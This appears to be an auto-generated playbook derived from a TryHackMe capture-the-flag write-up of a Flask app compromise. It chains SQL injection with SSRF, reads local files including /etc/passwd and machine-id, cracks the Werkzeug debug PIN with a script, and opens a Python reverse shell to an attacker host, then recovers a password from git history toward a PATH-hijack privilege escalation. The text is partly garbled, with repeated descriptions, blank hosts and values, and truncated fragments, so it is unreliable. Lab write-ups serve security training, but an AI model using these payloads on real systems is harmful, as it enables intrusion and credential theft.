# The Bandit Surfer

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-90628D7A4E0EE4F6`
> Repository: Elyasuuuuu/write-up
> Original path: TryHackMe/AdventOfCyber'23-4-the-bandit-surfer.md
> Source: https://github.com/Elyasuuuuu/write-up/blob/601933df3314a85d7fd873102befe0d8d300a458/TryHackMe/AdventOfCyber'23-4-the-bandit-surfer.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Advent of Cyber '23 — Side Quest 4 (finale). A Flask application vulnerable to SQL injection that doubles as SSRF, leading to Werkzeug console RCE, then privilege escalation via git history and PATH hijacking on [. Objectives: Obtain user.txt as mcskidy Escalate to root and read root.txt + yetikey4.txt

## Concept

Advent of Cyber '23 — Side Quest 4 (finale). A Flask application vulnerable to SQL injection that doubles as SSRF, leading to Werkzeug console RCE, then privilege escalation via git history and PATH hijacking on [. Objectives: Obtain user.txt as mcskidy Escalate to root and read root.txt + yetikey4.txt

## Objective

Reproduce the documented solution for The Bandit Surfer and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Nmap
- Nmap (command 2)
- SQL injection discovery
- SQL injection discovery (command 2)

## Tools

nmap, curl, python, file, git

## Phases

### analysis: Nmap

Primary service: port 8000 — Flask app serving three elf SVG images. Each image links to: Testing id=' triggers a 500 error with Flask debugger — Werkzeug debug mode is enabled. The /console endpoint exists but requires a PIN. The id parameter and debug console immediately suggest SQLi → SSRF → PIN crack → RCE.

```bash
nmap -sS -p-
```

### analysis: Nmap (command 2)

Primary service: port 8000 — Flask app serving three elf SVG images. Each image links to: Testing id=' triggers a 500 error with Flask debugger — Werkzeug debug mode is enabled. The /console endpoint exists but requires a PIN. The id parameter and debug console immediately suggest SQLi → SSRF → PIN crack → RCE.

Documented artifact:
http://:8000/download?id=1

### exploitation: SQL injection discovery

The error reveals string formatting in the query: UNION injection controls the returned URL: The backend uses pycurl to fetch that URL — combining SQLi with SSRF.

```python
query = "SELECT url FROM elves WHERE url_id = '%s'" % (file_id)
```

**Expected:** reveals string formatting in the query: UNION injection controls the returned URL: The backend uses pycurl to fetch that URL — combining SQLi with SSRF.

### exploitation: SQL injection discovery (command 2)

The error reveals string formatting in the query: UNION injection controls the returned URL: The backend uses pycurl to fetch that URL — combining SQLi with SSRF.

```bash
/download?id=1' AND 1=0 UNION ALL SELECT 'http://127.0.0.1:8000/test' WHERE ''='
```

**Expected:** reveals string formatting in the query: UNION injection controls the returned URL: The backend uses pycurl to fetch that URL — combining SQLi with SSRF.

### analysis: LFI via file://

Confirms: Flask user: mcskidy Flask path: /home/mcskidy/.local/lib/python3.8/site-packages/flask/app.py Files needed for PIN cracking:

```bash
/download?id=1' AND 1=0 UNION ALL SELECT 'file:///etc/passwd' WHERE ''='
/download?id=1' AND 1=0 UNION ALL SELECT 'file:///home/mcskidy/app/app.py' WHERE ''='
```

### analysis: LFI via file:// (command 2)

Confirms: Flask user: mcskidy Flask path: /home/mcskidy/.local/lib/python3.8/site-packages/flask/app.py Files needed for PIN cracking:

```bash
file:///etc/machine-id
file:///sys/class/net/eth0/address
file:///proc/self/cgroup
```

### exploitation: Initial access — Werkzeug PIN crack

The Flask debug PIN is a SHA1 hash of public + private machine bits. Reference script (adapt MAC and machine-id to your instance): Open http://:8000/console, enter PIN.

```python
import hashlib
from itertools import chain

probably_public_bits = [
    "mcskidy",
    "flask.app",
    "Flask",
    "/home/mcskidy/.local/lib/python3.8/site-packages/flask/app.py",
]

private_bits = [
    str(0x024BAA220669),              # MAC eth0 decimal — YOUR VALUE
    b"",             # from /etc/machine-id
]

h = hashlib.sha1()
for bit in chain(probably_public_bits, private_bits):
    if isinstance(bit, str):
        bit = bit.encode("utf-8")
    h.update(bit)
h.update(b"cookiesalt")
h.update(b"pinsalt")
num = f"{int(h.hexdigest(), 16):09d}"[:9]
print("-".join(num[x:x+3] for x in range(0, 9, 3)))
```

### exploitation: Shell via console

Reverse shell in the Python debugger: Or inject your SSH public key into /home/mcskidy/.ssh/authorized_keys.

```python
import socket,subprocess,os
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("",9001))
os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2)
import pty; pty.spawn("sh")
```

### exploitation: Shell via console (command 2)

Reverse shell in the Python debugger: Or inject your SSH public key into /home/mcskidy/.ssh/authorized_keys.

```bash
ssh mcskidy@
cat ~/user.txt
```

### analysis: mcskidy password from Git history

An older commit contains a MySQL password in app.py — reused as the system password for mcskidy. Output: /home/mcskidy first in secure_path enables PATH hijacking.

```bash
cd ~/app
git log
git show HEAD~2
```

**Expected:** Output: /home/mcskidy first in secure_path enables PATH hijacking.

### analysis: mcskidy password from Git history (command 2)

An older commit contains a MySQL password in app.py — reused as the system password for mcskidy. Output: /home/mcskidy first in secure_path enables PATH hijacking.

```bash
sudo -l
# Enter recovered password
```

**Expected:** Output: /home/mcskidy first in secure_path enables PATH hijacking.

### analysis: mcskidy password from Git history (command 3)

An older commit contains a MySQL password in app.py — reused as the system password for mcskidy. Output: /home/mcskidy first in secure_path enables PATH hijacking.

Documented artifact:
User mcskidy may run the following commands on proddb:
    (root) /usr/bin/bash /opt/check.sh

secure_path=/home/mcskidy:/usr/local/sbin:...

**Expected:** Output: /home/mcskidy first in secure_path enables PATH hijacking.

## Lessons Learned

- The final AoC 2023 side quest ties web exploitation to a subtle Linux privesc — disabling a single builtin can be enough when PATH order is attacker-controlled.

## Source

- Repository: `Elyasuuuuu/write-up`
- Path: `TryHackMe/AdventOfCyber'23-4-the-bandit-surfer.md`
- Commit: `601933df3314a85d7fd873102befe0d8d300a458`
- URL: https://github.com/Elyasuuuuu/write-up/blob/601933df3314a85d7fd873102befe0d8d300a458/TryHackMe/AdventOfCyber'23-4-the-bandit-surfer.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
